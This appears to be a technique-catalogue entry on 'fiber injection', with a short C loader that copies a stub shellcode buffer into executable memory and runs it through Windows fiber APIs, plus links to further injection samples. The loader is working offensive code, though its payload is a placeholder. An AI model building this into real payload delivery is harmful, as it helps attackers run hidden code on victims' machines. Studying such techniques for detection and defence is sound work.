# Fiber Injection

## Summary
Executing a payload with a fiber instead of a thread.
This technique utilizes `ConvertThreadToFiber`, `CreateFiber`, and `SwitchToFiber` in place of `CreateThread`/`CreateRemoteThread`.  

## Examples
### Shellcode Execution through Fibers, ired.team
Basic example with corrected comments and the shellcode buffer swapped for a stub.
```c
#include <Windows.h>

int main()
{
	//convert main thread to fiber
	PVOID mainFiber = ConvertThreadToFiber(NULL);

 	unsigned char shellcode[] = "\xcc\xcc\xcc";

	PVOID shellcodeLocation = VirtualAlloc(0, sizeof shellcode, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
	memcpy(shellcodeLocation, shellcode, sizeof shellcode);

	//	create a fiber that will execute the shellcode
	PVOID shellcodeFiber = CreateFiber(NULL, (LPFIBER_START_ROUTINE)shellcodeLocation, NULL);
	
	// manually schedule the fiber that will execute our shellcode
	SwitchToFiber(shellcodeFiber);

	return 0;
}
```
Source: [Shellcode Execution through Fibers, ired.team](https://www.ired.team/offensive-security/code-injection-process-injection/executing-shellcode-with-createfiber)

### `windows-injection`, [@Udayveer17](https://github.com/Udayveer17)
[@Udayveer17](https://github.com/Udayveer17)'s `windows-injection` repository has some more complete examples of fundamental fiber injection.  
* fiber-basic-injection.c: Example of fiber injection ported from `windows-injection`
* fiber-callback-injection.c: Example of fiber callback injection ported from `windows-injection`

## References
* [Shellcode Execution through Fibers, ired.team](https://www.ired.team/offensive-security/code-injection-process-injection/executing-shellcode-with-createfiber)
* [Fibers Shellcode Execution, infiltr8](https://infiltr8.io/redbook/redteam/weapon/code-and-process-injection/fibers-shellcode-execution/)
* [Fiber.c, Udayveer17](https://github.com/Udayveer17/windows-injections/blob/main/fiber-injection/Fiber.c)
* [callback-fiber.c, Udayveer17](https://github.com/Udayveer17/windows-injections/blob/main/fiber-injection/callback-fiber.c)
